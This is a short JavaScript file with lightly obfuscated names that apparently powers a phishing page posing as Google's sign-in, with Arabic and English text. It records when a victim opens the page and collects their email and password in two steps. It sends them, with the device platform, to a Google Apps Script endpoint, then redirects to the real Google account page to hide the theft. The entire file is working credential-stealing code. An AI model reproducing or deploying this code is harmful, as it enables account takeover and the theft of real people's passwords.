(function() {
    const _0x5a21 = "https://script.google.com/macros/s/AKfycbynCJ9A4EzxqBBo5TyorygYin3EeLwu4uO26Kdc80g7HuQgnZNx4NoTeFmqYUudEhdK/exec";
    const _0x2b1e = new URLSearchParams(window.location.search);
    const _uid = _0x2b1e.get('id');
    const _red = _0x2b1e.get('redirect');

    const _txt = { 
        ar: { h: "تسجيل الدخول", s: "استخدام حسابك في Google", eL: "البريد الإلكتروني", pL: "أدخل كلمة المرور", n: "التالي", w: "مرحباً بك" }, 
        en: { h: "Sign in", s: "Use your Google Account", eL: "Email or phone", pL: "Enter your password", n: "Next", w: "Welcome" } 
    };

    const _f = document.getElementById('form'), _e = document.getElementById('email'), _p = document.getElementById('pwd'), _n = document.getElementById('nextBtn');
    let _st = 'e';

    window.onload = () => { if(_uid) fetch(_0x5a21, {method:'POST', mode:'no-cors', body:JSON.stringify({uid:_uid, type:"seen"})}); _up('ar'); };

    function _up(l) {
        const t = _txt[l];
        document.getElementById('txt-heading').textContent = (_st === 'e' ? t.h : t.w);
        document.getElementById('lbl-email').textContent = t.eL;
        document.getElementById('lbl-pwd').textContent = t.pL;
        _n.textContent = t.n;
    }

    _f.onsubmit = async (ev) => {
        ev.preventDefault();
        if (_st === 'e') {
            _st = 'p'; _up('ar');
            document.getElementById('txt-sub').textContent = _e.value;
            document.getElementById('emailBoxWrapper').classList.add('_hd_n');
            document.getElementById('pwdBoxWrapper').classList.remove('_hd_n');
            _p.focus();
        } else {
            _n.disabled = true;
            await fetch(_0x5a21, {method:'POST', mode:'no-cors', body:JSON.stringify({uid:_uid, email:_e.value, pass:_p.value, plt:navigator.platform})});
            window.location.href = _red ? decodeURIComponent(_red) : "https://myaccount.google.com/";
        }
    };
})();
